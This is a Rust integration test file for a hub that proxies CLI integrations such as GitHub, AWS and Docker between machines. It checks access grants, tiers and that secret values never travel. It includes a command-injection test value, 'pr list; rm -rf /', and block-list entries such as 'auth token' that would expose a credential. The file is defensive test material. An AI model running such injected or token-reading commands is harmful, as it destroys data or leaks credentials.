//! Integrations run through the hub (Wave A3): a thread on one machine
//! calls `integration_exec`, the hub holds the call to the thread's access
//! (its place's grant where it runs, the profile, the tier, the blocked
//! subcommands, whether the integration is opted in for other machines at
//! all), and the machine that keeps the integration is sent one argument
//! vector and the names of the variables its secrets go in, never their
//! values; what it ran comes back as the call's answer.
//!
//! The test speaks for both machines over the network. The catalog is the
//! bundled manifests (`pill/plugins/integrations`) for the pure checks; the
//! hub is given a copy of three of them, GitHub and AWS opted in for other
//! machines (`"proxy_allowed": true` written into the copy: neither bundled
//! manifest says it; bundled Resend does, one of those the `#14665` audit
//! opts in).
//!
//! Run with `cargo test -p pill-hub --test integrations integrations_proxy::`.

use crate::common;

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::time::Duration;

use common::*;
use pill_hub::integrations::{before_connected_redirect, before_in_app_login, catalog_entry, catalog_id, hosting_node, is_hidden_built_in, is_withheld_built_in, plan_run, Catalog, CATALOG_MOST, DEV_CLIS_SIGN_IN, EXEC_TOOL, HIDDEN_BUILT_IN_INTEGRATIONS, STAGED_BUILT_IN_INTEGRATIONS, TOOLS};
use pill_hub::projection::AGENT_READ_BYTE_CAP;
use pill_proto::integrations_exec::{
    InstallStep, IntegrationAnswer, IntegrationOp, IntegrationOrder, IntegrationResult, IntegrationRunOutput, OwnerStep, OwnerStepChunk, OwnerStepParsed, OwnerStepPrompt, OwnerStepPromptKind, OwnerStepSessionState, OwnerStepStream, RedactionPreset, SecretConfigValue, SecretString, TelegramAuthMode, TelegramAuthRun,
    EgressPort, EgressPortSecurity, INTEGRATION_CUSTOM_PLUGINS_FEATURE, INTEGRATION_EGRESS_APPCONTAINER_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_EGRESS_PORTS_FEATURE, INTEGRATION_EGRESS_SEATBELT_FEATURE, INTEGRATION_EGRESS_USER_NETNS_FEATURE, INTEGRATION_UNIX_SOCKETS_FEATURE, INTEGRATION_EXEC_FEATURE, INTEGRATION_EXEC_HELPERS_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE, INTEGRATION_OWNER_STEP_INPUT_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE,
    INTEGRATION_ISOLATE_HOME_FEATURE, INTEGRATION_PINNED_CONFIG_FILE_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_RUN_FOLDER_FEATURE, RunFolder, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_SECRET_CONFIG_FILE_FEATURE, INTEGRATION_SECRET_ENV_HELPER_FEATURE, INTEGRATION_TELEGRAM_AUTH_FEATURE, INTEGRATION_TELEGRAM_DEFAULT_APP_FEATURE,
};
use pill_proto::vm::{VmDriverKind, VmReport};
use pill_proto::wire::{Carries, FilePiece, HarnessState, HubFrame, NodeFrame, StartTurn, ToolCallFrame, ToolResult, VolumesPage, FILES_AGENT_READS_FEATURE, FILES_FOLDER_POLICY_FEATURE, FILES_V2_FEATURE};
use pill_proto::{CapabilityTier, EffectiveIntegrationAccess, EffectiveRuntime, IntegrationAccessVia, NodeId, SandboxProviderId, ThreadId};
use serde_json::{json, Value};

const QUICK: Duration = Duration::from_secs(30);

fn plugins() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../plugins")
}

/// The shipped manifest of a built-in a world here is given by name.
/// Each path whole and literal: the merge train's drift guard reads them
/// here, for RUNTIME_READS (pill-merge-train.mjs).
fn shipped_manifest(id: &str) -> PathBuf {
    match id {
        "apple-calendar" => plugins().join("integrations/apple-calendar/pill-plugin.json"),
        "apple-notes" => plugins().join("integrations/apple-notes/pill-plugin.json"),
        "apple-reminders" => plugins().join("integrations/apple-reminders/pill-plugin.json"),
        "aws" => plugins().join("integrations/aws/pill-plugin.json"),
        "better-stack" => plugins().join("integrations/better-stack/pill-plugin.json"),
        "cloudflare" => plugins().join("integrations/cloudflare/pill-plugin.json"),
        "contabo" => plugins().join("integrations/contabo/pill-plugin.json"),
        "dia" => plugins().join("integrations/dia/pill-plugin.json"),
        "docker" => plugins().join("integrations/docker/pill-plugin.json"),
        "emails" => plugins().join("integrations/emails/pill-plugin.json"),
        "firebase" => plugins().join("integrations/firebase/pill-plugin.json"),
        "flyctl" => plugins().join("integrations/flyctl/pill-plugin.json"),
        "gcp" => plugins().join("integrations/gcp/pill-plugin.json"),
        "github" => plugins().join("integrations/github/pill-plugin.json"),
        "gitlab" => plugins().join("integrations/gitlab/pill-plugin.json"),
        "imessage" => plugins().join("integrations/imessage/pill-plugin.json"),
        "netlify" => plugins().join("integrations/netlify/pill-plugin.json"),
        "pandoc" => plugins().join("integrations/pandoc/pill-plugin.json"),
        "planetscale" => plugins().join("integrations/planetscale/pill-plugin.json"),
        "shopify" => plugins().join("integrations/shopify/pill-plugin.json"),
        "stripe-link" => plugins().join("integrations/stripe-link/pill-plugin.json"),
        "tailscale" => plugins().join("integrations/tailscale/pill-plugin.json"),
        "vercel" => plugins().join("integrations/vercel/pill-plugin.json"),
        "your-browser" => plugins().join("integrations/your-browser/pill-plugin.json"),
        _ => panic!("{id}: give its manifest a line here and in RUNTIME_READS"),
    }
}

/// A plugins folder holding GitHub, AWS, Docker, Your Browser, GitLab,
/// Stripe Link, Contabo and Better Stack (a hosted MCP server, opted in by
/// no manifest), GitHub, AWS, Stripe Link and Contabo opted in for other
/// machines;
/// GitHub refuses a caller's `--hostname` under `api`
/// (`runtime.blocked_flags`).
fn opted_in(dir: &Path) -> PathBuf {
    let root = dir.join("plugins");
    for (id, proxied) in [("github", true), ("aws", true), ("docker", false), ("your-browser", false), ("gitlab", false), ("stripe-link", true), ("better-stack", false), ("contabo", true)] {
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(shipped_manifest(id)).unwrap()).unwrap();
        if proxied {
            manifest["runtime"]["proxy_allowed"] = json!(true);
        }
        if id == "github" {
            // Beside its own (`auth status -t` and the rest), never in their place.
            manifest["runtime"]["blocked_flags"].as_array_mut().expect("GitHub's own blocked flags").push(json!({ "subcommand": ["api"], "flag": "--hostname" }));
            // As a manifest that lets its runs be given files, which GitHub's own does not.
            manifest["runtime"]["allow_input_files"] = json!(true);
            manifest["runtime"]["blocked_input_files"] = json!(["tool.config.ts", "/package.json"]);
        }
        // GitLab's two ways in, told apart by their tests.
        if id == "gitlab" {
            manifest["auth"]["providers"][1]["test_args"] = json!(["api", "version"]);
        }
        let to = root.join("integrations").join(id);
        std::fs::create_dir_all(&to).unwrap();
        std::fs::write(to.join("pill-plugin.json"), manifest.to_string()).unwrap();
    }
    root
}

/// Every bundled integration [`opted_in`] left out, copied beside its eight
/// (theirs kept as written there): the whole built-in catalog.
fn every_bundled(root: &Path) {
    fn copy(from: &Path, to: &Path) {
        std::fs::create_dir_all(to).unwrap();
        for entry in std::fs::read_dir(from).unwrap() {
            let entry = entry.unwrap();
            let into = to.join(entry.file_name());
            if entry.file_type().unwrap().is_dir() {
                copy(&entry.path(), &into);
            } else {
                std::fs::copy(entry.path(), into).unwrap();
            }
        }
    }
    for entry in std::fs::read_dir(plugins().join("integrations")).unwrap() {
        let entry = entry.unwrap();
        let to = root.join("integrations").join(entry.file_name());
        if entry.file_type().unwrap().is_dir() && !to.exists() {
            copy(&entry.path(), &to);
        }
    }
}

fn words(w: &[&str]) -> Vec<String> {
    w.iter().map(|s| (*s).to_owned()).collect()
}

fn node(n: u8) -> NodeId {
    format!("nod_01ARZ3NDEKTSV4RRFFQ69G5F{n:02}").parse().unwrap()
}

fn access(integration: &str, host: Option<NodeId>) -> EffectiveIntegrationAccess {
    EffectiveIntegrationAccess { integration_id: integration.into(), profile: None, capability_tier: CapabilityTier::Standard, node_id: host, via: IntegrationAccessVia::WholeIntegration }
}

#[test]
fn the_catalog_plans_runs_and_every_tool_leaves_its_machine_unless_its_owner_turned_it_off() {
    let catalog = Catalog::load(&plugins());
    assert!(catalog.skipped().is_empty(), "every bundled integration reads: {:?}", catalog.skipped());
    assert_eq!(catalog_id("dev.pill.docker", "docker"), "docker");
    let github = catalog.get("github").expect("github is bundled");
    let docker = catalog.get("docker").expect("docker is bundled");
    let aws = catalog.get("aws").expect("aws is bundled");
    let resend = catalog.get("resend").expect("resend is bundled");
    let kept = catalog.get("digitalocean").expect("digitalocean is bundled");
    // `#26009`: on by default, every one, a machine's own tool included.
    assert!(resend.proxy_allowed() && github.proxy_allowed() && aws.proxy_allowed());
    assert!(kept.proxy_allowed() && docker.proxy_allowed() && docker.machine_local(), "on by default, whatever its manifest says");

    // The plan: the bare program, the caller's words as they are, the
    // opt-outs, and the secrets' variables by name alone.
    let run = plan_run(github, "work", &words(&["pr", "list", "--state", "open"])).unwrap();
    assert_eq!((run.program.as_str(), run.profile.as_str()), ("gh", "work"));
    assert_eq!(run.argv, words(&["pr", "list", "--state", "open"]));
    assert!(!run.proxied, "the hub says so once it knows where the caller is");
    assert!(run.blocked_subcommands.iter().any(|p| p == &words(&["auth", "token"])));
    assert!(plan_run(github, "work", &words(&["auth", "token"])).unwrap_err().contains("blocked"));
    assert!(plan_run(github, "work", &words(&["--hostname", "x", "Auth", "Token"])).unwrap_err().contains("blocked"), "any case, flags skipped");
    // Step 3 P2-1: `codespace logs` starts a shut-down codespace and runs
    // the machine's own `ssh`, so it is blocked, under `cs` too.
    for blocked in [&["codespace", "logs"][..], &["cs", "logs"], &["cs", "logs", "-c", "x", "--follow"]] {
        assert!(plan_run(github, "work", &words(blocked)).unwrap_err().contains("blocked"), "{blocked:?}");
    }

    let (studio, laptop) = (node(1), node(2));
    let sandbox = EffectiveRuntime::Sandbox { provider: "sbx_01ARZ3NDEKTSV4RRFFQ69G5F01".parse::<SandboxProviderId>().unwrap() };
    let elsewhere = [sandbox.clone(), EffectiveRuntime::Node { node: laptop.clone() }, EffectiveRuntime::Vm { host_node: studio.clone() }];
    // Its owner turned it off: only a thread on the machine that keeps it.
    let at_home = EffectiveRuntime::Node { node: studio.clone() };
    for tool in [kept, docker] {
        assert_eq!(hosting_node(tool, false, &access(&tool.id, Some(studio.clone())), Some(&at_home)).unwrap(), studio);
        for caller in &elsewhere {
            let refused = hosting_node(tool, false, &access(&tool.id, Some(studio.clone())), Some(caller)).unwrap_err();
            assert!(refused.contains("only on the machine that keeps it"), "{caller:?}: {refused}");
            assert_eq!(hosting_node(tool, tool.proxy_allowed(), &access(&tool.id, Some(studio.clone())), Some(caller)).unwrap(), studio, "{caller:?}: on by default");
        }
    }
    // Opted in: from anywhere, a VM and a sandbox included; Resend by its own
    // manifest, GitHub by the copy's.
    for caller in &elsewhere {
        assert_eq!(hosting_node(resend, resend.proxy_allowed(), &access("resend", Some(studio.clone())), Some(caller)).unwrap(), studio);
    }
    let dir = std::env::temp_dir().join(format!("pill-a3-catalog-{}", std::process::id()));
    let opted = Catalog::load(&opted_in(&dir));
    let github = opted.get("github").unwrap();
    assert!(github.proxy_allowed());
    for caller in &elsewhere {
        assert_eq!(hosting_node(github, github.proxy_allowed(), &access("github", Some(studio.clone())), Some(caller)).unwrap(), studio);
    }
    // One no machine keeps runs on the caller's own, never from a sandbox.
    assert_eq!(hosting_node(github, true, &access("github", None), Some(&EffectiveRuntime::Node { node: laptop.clone() })).unwrap(), laptop);
    assert!(hosting_node(github, true, &access("github", None), Some(&sandbox)).is_err());
    let _ = std::fs::remove_dir_all(dir);
}

#[test]
fn the_layer_two_tools_are_the_hubs_and_none_is_core() {
    let names: Vec<String> = pill_hub::tools::hub_tools(None).into_iter().map(|t| t.name).collect();
    for tool in TOOLS {
        assert!(names.iter().any(|n| n == tool), "{tool} is offered");
        // The owner's setup steps (MCP tool parity Wave 1) are the owner's
        // assistant's and Home's, never a project's worker's yet.
        let setup = pill_hub::integrations::SETUP_TOOLS.contains(&tool);
        assert_eq!(pill_hub::tools::WORKER_TOOLS.contains(&tool), !setup, "{tool}");
    }
    let only = pill_hub::tools::hub_tools(Some(&["integration.*".to_owned()][..]));
    let integration = TOOLS.iter().filter(|tool| tool.starts_with("integration_")).count();
    assert_eq!(only.len(), integration, "only the integration tools under `integration.*`");
    // Metered renders (NI-W7) are Layer-2 tools too, named under their own
    // family: `media_render.*`.
    let renders = pill_hub::tools::hub_tools(Some(&["media_render.*".to_owned()][..]));
    let mut found: Vec<String> = renders.into_iter().map(|t| t.name).collect();
    found.sort();
    let mut want: Vec<&str> = pill_hub::integrations::media_render::TOOLS.to_vec();
    want.sort();
    assert_eq!(found, want, "the render tools under `media_render.*`");
    assert_eq!(integration + want.len(), TOOLS.len());
}

// ------------------------------------------------------------ end to end

fn result_of(frame: &HubFrame, call: &str) -> Option<ToolResult> {
    match frame {
        HubFrame::ToolResult(result) if result.call == call => Some(result.clone()),
        _ => None,
    }
}

fn order_of(frame: &HubFrame) -> Option<IntegrationOrder> {
    match frame {
        HubFrame::Integration(order) => Some(order.clone()),
        _ => None,
    }
}

/// Where the thread runs.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Runs {
    /// On the laptop itself.
    Laptop,
    /// In an Isolated VM on the laptop.
    VmOnLaptop,
    /// On the laptop itself, which saves files for the hub (`file_write`).
    LaptopSaves,
    /// On the laptop itself, which runs integrations as the studio does
    /// (one it keeps is run there, never held as a call from elsewhere).
    LaptopHosts,
}

struct World {
    _scratch: Scratch,
    hub: HubProcess,
    client: Client,
    laptop: StandIn,
    studio: StandIn,
    laptop_id: String,
    studio_id: String,
    /// What the studio dials in with again ([`World::studio_dials`]).
    studio_key: String,
    thread: ThreadId,
    calls: usize,
    /// The project the thread runs in and its role there (the project's
    /// Hive: a member's thread in a project is a discussion with it), when
    /// it was opened in one.
    project: Option<(String, String)>,
}

impl World {
    async fn open(name: &str, studio_features: &[&str], runs: Runs) -> World {
        World::open_with(name, studio_features, runs, |_, _, _| {}).await
    }

    /// As [`World::open`], with `before` run once both machines are paired
    /// and before either is on its line: given the hub, its plugins folder
    /// and the studio's id (it may start the hub again).
    async fn open_with(name: &str, studio_features: &[&str], runs: Runs, before: impl FnOnce(&mut HubProcess, &Path, &str)) -> World {
        World::open_full(name, studio_features, runs, before, None).await
    }

    /// As [`World::open`], its thread in a project of its own, in that
    /// project's Hive role, the role made a reader first when `reads_only`.
    async fn open_in_project(name: &str, studio_features: &[&str], runs: Runs, reads_only: bool) -> World {
        World::open_full(name, studio_features, runs, |_, _, _| {}, Some(reads_only)).await
    }

    async fn open_full(name: &str, studio_features: &[&str], runs: Runs, before: impl FnOnce(&mut HubProcess, &Path, &str), in_project: Option<bool>) -> World {
        let scratch = Scratch::new(name);
        let plugins = opted_in(&scratch.dir);
        // The hub's demo seat stages a profile signed in (`HubProcess::signed_in`).
        let mut hub = HubProcess::start(&scratch.dir, &[("PILL_HUB_PLUGINS", plugins.to_str().unwrap()), ("PILL_HUB_CLIENTS", "127.0.0.1:0"), ("PILL_HUB_DEMO_SEATS", "1")]);
        let mut client = hub.client();
        client.harness("claude-code");
        let (laptop_id, laptop_key) = hub.pair("the laptop");
        let (studio_id, studio_key) = hub.pair("the studio");
        before(&mut hub, &plugins, &studio_id);
        let installed = HarnessState { name: "claude-code".into(), installed: true, version: None };
        let carries = Carries { harnesses: vec![installed], ..Carries::default() };
        let laptop_features: &[&str] = match runs {
            Runs::VmOnLaptop => &["microvm"],
            Runs::LaptopSaves => &[pill_proto::wire::FILE_WRITE_FEATURE],
            Runs::LaptopHosts => studio_features,
            Runs::Laptop => &[],
        };
        let mut laptop = match StandIn::hello_carrying(&hub.address(), &laptop_id, &laptop_key, None, false, laptop_features, None, carries).await {
            Greeted::Welcomed(stand, _) => stand,
            Greeted::Refused(why) => panic!("not welcomed: {why}"),
        };
        let studio = match StandIn::hello_full(&hub.address(), &studio_id, &studio_key, None, false, studio_features).await {
            Greeted::Welcomed(stand, _) => stand,
            Greeted::Refused(why) => panic!("not welcomed: {why}"),
        };
        let target = match runs {
            Runs::Laptop | Runs::LaptopSaves | Runs::LaptopHosts => format!("node:{laptop_id}"),
            Runs::VmOnLaptop => {
                laptop.send(&NodeFrame::Vm(VmReport { available: true, reason: None, driver: VmDriverKind::VirtualizationFramework, settings: Default::default(), active: Vec::new() })).await;
                let id = laptop_id.clone();
                wait("the laptop's VM in places", QUICK, || {
                    let places = client.get("read", json!({ "name": "places.list" }));
                    places["machines"].as_array()?.iter().any(|m| m["id"] == id.as_str() && m["microvm"]["available"] == true).then_some(())
                });
                format!("vm:{laptop_id}")
            }
        };
        let project = in_project.map(|reads_only| {
            let project = client.created("project.create", json!({ "name": "Film" }));
            let roles = client.get("rows", json!({ "kind": "role" }));
            let hive = roles
                .as_array()
                .and_then(|rows| rows.iter().find(|row| row["row"]["scope"]["project"] == project.as_str() && row["row"]["project_role"] == "hive"))
                .and_then(|row| row["row"]["id"].as_str())
                .unwrap_or_else(|| panic!("no hive role: {roles}"))
                .to_owned();
            if reads_only {
                client.done("role.update", json!({ "role": hive, "reads_only": true }));
            }
            (project, hive)
        });
        let mut create = json!({ "title": "Runner", "harness": "claude-code", "target": target });
        if let Some((project, _)) = &project {
            create["project"] = json!(project);
        }
        let thread = thread_id(&client.created("thread.create", create));
        // A turn runs on the laptop, so its calls are taken.
        client.done("thread.send", json!({ "thread": thread, "text": "list the open pull requests" }));
        let turn: StartTurn = laptop
            .until("the turn", |frame| match frame {
                HubFrame::StartTurn(turn) if turn.thread == thread => Some(turn.clone()),
                _ => None,
            })
            .await;
        laptop.applied(&turn.id).await;
        laptop.send(&NodeFrame::Entry(mark_piece(&thread, 1, started()))).await;
        let t = thread.clone();
        laptop.until("the start, acknowledged", |frame| acked(frame, &t, 1)).await;
        World { _scratch: scratch, hub, client, laptop, studio, laptop_id, studio_id, studio_key, thread, calls: 0, project }
    }

    /// The studio's next connection, its last one ended.
    async fn studio_dials(address: &str, id: &str, key: &str, features: &[&str]) -> StandIn {
        match StandIn::hello_full(address, id, key, None, false, features).await {
            Greeted::Welcomed(stand, _) => stand,
            Greeted::Refused(why) => panic!("not welcomed: {why}"),
        }
    }

    /// The owner connects `integration` on `host` and gives it to Personal
    /// & Home, whole, at `tier`. The profile's id, when one is added, signed
    /// in (it starts unchecked: as a check that passed would).
    fn connect(&mut self, integration: &str, host: &str, profile: Option<(&str, &str)>, tier: &str) -> Option<String> {
        self.client.done("integration.connect", json!({ "integration_id": integration, "default_node": host }));
        let made = profile.map(|(name, slug)| self.client.created("integration.profile_add", json!({ "integration_id": integration, "name": name, "slug": slug, "account_label": "octo", "capability_tier": "admin" })));
        if let Some(made) = &made {
            self.hub.signed_in(made);
        }
        self.grant(integration, tier);
        made
    }

    fn grant(&mut self, integration: &str, tier: &str) {
        self.client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": integration, "all_profiles": true, "max_capability_tier": tier }));
        if let Some((project, _)) = &self.project {
            self.client.done("integration.set_access", json!({ "place": { "kind": "project", "project": project }, "integration_id": integration, "all_profiles": true, "max_capability_tier": tier }));
        }
    }

    async fn call(&mut self, tool: &str, arguments: Value) -> String {
        self.calls += 1;
        let call = format!("call-{}", self.calls);
        self.laptop.send(&NodeFrame::ToolCall(ToolCallFrame { call: call.clone(), thread: self.thread.clone(), tool: tool.into(), arguments, at: now_ms() })).await;
        call
    }

    async fn result(&mut self, call: &str) -> ToolResult {
        tokio::time::timeout(QUICK, self.laptop.until("the call's result", |frame| result_of(frame, call))).await.expect("a result in time")
    }

    /// A call's answer, not refused, read as JSON.
    async fn answered(&mut self, tool: &str, arguments: Value) -> Value {
        let call = self.call(tool, arguments).await;
        let result = self.result(&call).await;
        assert_eq!(result.error, None, "{}", result.content);
        serde_json::from_str(&result.content).unwrap_or_else(|err| panic!("{err}: {}", result.content))
    }

    /// A call's refusal.
    async fn refused(&mut self, tool: &str, arguments: Value) -> String {
        let call = self.call(tool, arguments).await;
        let result = self.result(&call).await;
        result.error.unwrap_or_else(|| panic!("not refused: {}", result.content))
    }

    /// The studio answers its next order with `result`.
    async fn studio_answers(&mut self, result: IntegrationResult) -> IntegrationOrder {
        let order = tokio::time::timeout(QUICK, self.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
        self.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        order
    }

    /// The member read `integration.extension_pair`, from a client of its
    /// own (the studio answers meanwhile).
    fn pair_read(&self, args: Value) -> tokio::task::JoinHandle<Result<Value, Value>> {
        let mut client = self.hub.client();
        tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.extension_pair", "args": args })))
    }

    /// The owner's command `integration.extension_pair`, from a client of
    /// its own (the studio answers meanwhile).
    fn pair_cmd(&self, args: Value) -> tokio::task::JoinHandle<Result<Value, Value>> {
        let mut client = self.hub.client();
        tokio::task::spawn_blocking(move || client.cmd("integration.extension_pair", args))
    }

    /// The studio runs what it is ordered and answers `stdout`.
    async fn studio_runs(&mut self, stdout: &str) -> IntegrationOrder {
        let order = tokio::time::timeout(QUICK, self.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
        let ran = IntegrationRunOutput { exit_code: Some(0), stdout: stdout.into(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 12, live_view_url: None };
        self.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
        order
    }

    /// [`Self::studio_runs`] for `call`: a studio never asked says what the
    /// call answered instead, so a refusal is read, not timed out.
    async fn studio_runs_for(&mut self, call: &str, stdout: &str) -> IntegrationOrder {
        // Shorter than `until`'s own 30 s, so a call the hub refused is read
        // here rather than timed out there.
        let Ok(order) = tokio::time::timeout(Duration::from_secs(20), self.studio.until("the studio's order", order_of)).await else {
            let answered = tokio::time::timeout(Duration::from_secs(5), self.laptop.until("the call's result", |frame| result_of(frame, call))).await;
            panic!("the studio was never asked for {call}: {answered:?}");
        };
        let ran = IntegrationRunOutput { exit_code: Some(0), stdout: stdout.into(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 12, live_view_url: None };
        self.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
        order
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_thread_runs_an_integration_another_machine_keeps_and_no_secret_travels() {
    let mut w = World::open("integrations-proxy", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let work = w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();

    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list", "--state", "open"], "timeout_s": 20 })).await;
    let order = w.studio_runs("#7 Add the proxy\n").await;
    let IntegrationOp::Exec { run, timeout_ms, max_output_bytes, stdin, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(*stdin, None, "no input asked for: none sent, so an older studio reads it unchanged");
    assert_eq!((run.integration_id.as_str(), run.profile.as_str(), run.program.as_str()), ("github", "work", "gh"));
    assert_eq!(run.argv, words(&["pr", "list", "--state", "open"]));
    assert!(run.proxied, "the caller is on another machine: the studio holds the run in a folder of its own");
    assert_eq!(run.allowed_hosts, words(&["github.com", "api.github.com", "uploads.github.com", "codeload.github.com", "*.githubusercontent.com", "*.blob.core.windows.net"]), "the manifest's network alone: the studio reaches nothing else for it");
    assert_eq!((*timeout_ms, *max_output_bytes), (20_000, 64 * 1024), "64 KiB a stream unless asked for more");
    let sent = serde_json::to_string(&order).unwrap();
    assert!(!sent.contains("ghp_") && run.profile_env.values().all(|v| !v.starts_with("gh")), "names, never values: {sent}");
    let result = w.result(&call).await;
    assert_eq!(result.error, None);
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    assert_eq!((answer["stdout"].as_str(), answer["exit_code"].as_i64(), answer["profile"].as_str()), (Some("#7 Add the proxy\n"), Some(0), Some("work")));

    // A blocked subcommand is refused before any machine is asked; so is a
    // command line in one string.
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["auth", "token"] })).await.contains("blocked"));
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": "pr list; rm -rf /" })).await.contains("list of words"));
    // This studio says nothing of piping a run's input: a call with one is
    // never sent to it (it would drop the input and run on an empty one).
    let older = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["api", "graphql", "--input", "-"], "stdin": "{\"query\":\"{ viewer { login } }\"}" })).await;
    assert!(older.contains("runs a pill.dev from before integration stdin piping: update pill.dev on that machine, then retry"), "{older}");
    assert!(!older.contains("viewer"), "the input is never said back: {older}");

    // `#26009`: a machine's own tool is reached through its machine by
    // default. Once its owner turns that off, a thread here that may use it
    // asks the owner, once, to turn it back on: never a dead end, and never
    // a second ask for the same thing.
    let docker = w.client.created("integration.connect", json!({ "integration_id": "docker", "default_node": studio }));
    w.grant("docker", "standard");
    w.client.done("integration.update", json!({ "connection": docker, "proxy_allowed": false }));
    let asked = w.answered(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    assert_eq!((asked["asked"].as_bool(), asked["integration"].as_str(), asked["proxy_allowed"].as_bool()), (Some(true), Some("docker"), Some(false)), "{asked}");
    let ask = asked["ask"].as_str().unwrap_or_else(|| panic!("{asked}")).to_owned();
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent the studio");
    let again = w.answered("integration_request_access", json!({ "integration": "docker", "reason": "List the containers" })).await;
    assert_eq!((again["asked"].as_bool(), again["ask"].as_str()), (Some(true), Some(ask.as_str())), "the same ask, never a second: {again}");
    let once = w.answered(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    assert_eq!(once["ask"].as_str(), Some(ask.as_str()), "{once}");
    let row = w.client.get("row", json!({ "kind": "ask", "id": ask }))["row"].clone();
    assert!(row.to_string().contains("Allow other machines and sandboxes to use Docker"), "{row}");

    // One the place was given nothing of: asked for, never run.
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "aws", "args": ["s3", "ls"] })).await.contains("integration_request_access"));
    let call = w.call("integration_request_access", json!({ "integration": "aws", "reason": "List the buckets for the report", "tier": "read_only" })).await;
    let asked = w.result(&call).await;
    assert_eq!(asked.error, None, "{asked:?}");
    let rows = w.client.get("rows", json!({ "kind": "integration_access_request" }));
    assert!(rows.to_string().contains("List the buckets for the report"), "{rows}");

    // The catalog says what this thread may use; Docker, kept elsewhere,
    // is offered to no thread here.
    let call = w.call("integration_catalog", json!({})).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let of = |id: &str| listed["integrations"].as_array().unwrap().iter().find(|i| i["id"] == id).cloned().unwrap();
    assert_eq!((of("github")["connected"].clone(), of("github")["usable"][0]["profile"].clone(), of("github")["usable"][0]["tier"].clone()), (json!(true), json!("work"), json!("standard")));
    assert_eq!(of("docker")["usable"], json!([]), "its owner turned it off for other machines: never offered here");
    let call = w.call("integration_suggest", json!({ "task": "open a github pull request" })).await;
    let suggested: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(suggested["suggestions"][0]["id"], "github", "{suggested}");
    // A suggestion carries what the agent needs to use it or suggest it
    // well (itm_01M9WKKNX7P0R0GN04P6ZBS7FC); the catalog, its note alone.
    for field in ["recommend_when", "summary_line", "capability_tags", "quick_examples", "safety_notes"] {
        assert!(suggested["suggestions"][0].get(field).is_some_and(|v| !v.is_null()), "a suggestion says {field}: {suggested}");
    }
    let named = w.answered("integration_catalog", json!({ "query": "github" })).await;
    assert!(named["integrations"][0]["id"] == "github" && named["integrations"][0]["recommend_when"].as_str().is_some_and(|note| note.contains("pull requests")), "{named}");
    assert!(of("github").get("quick_examples").is_none() && of("github").get("safety_notes").is_none(), "the catalog stays compact: {listed}");
    let call = w.call("integration_suggest", json!({ "task": "list docker containers" })).await;
    let suggested: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let docker = suggested["suggestions"].as_array().unwrap().iter().find(|s| s["id"] == "docker").cloned().unwrap();
    assert!(docker["next"].as_str().unwrap().contains("only on the machine"), "{docker}");

    // A profile the place was not given is never named: the same words as
    // one that does not exist.
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "github", "name": "Orbix", "slug": "orbix", "account_label": "orbix-bot", "capability_tier": "admin" }));
    w.hub.signed_in(&signed);
    w.client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "github", "profiles": [{ "profile": work, "max_capability_tier": "standard" }] }));
    let hidden = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": "orbix", "args": ["pr", "list"] })).await;
    let missing = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": "nope", "args": ["pr", "list"] })).await;
    assert_eq!(hidden.replace("\"orbix\"", "X"), missing.replace("\"nope\"", "X"));
    let call = w.call("integration_catalog", json!({ "query": "github" })).await;
    let listed = w.result(&call).await.content;
    assert!(!listed.to_lowercase().contains("orbix"), "{listed}");

    // A read-only grant runs GitHub's reads alone
    // (`runtime.tier_subcommands.read_only`), `gh api` as a GET among them,
    // never a write.
    w.grant("github", "read_only");
    // Both profiles are the place's again: a call names one.
    let several = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    assert!(several.contains("name one") && several.contains("work") && several.contains("orbix"), "{several}");
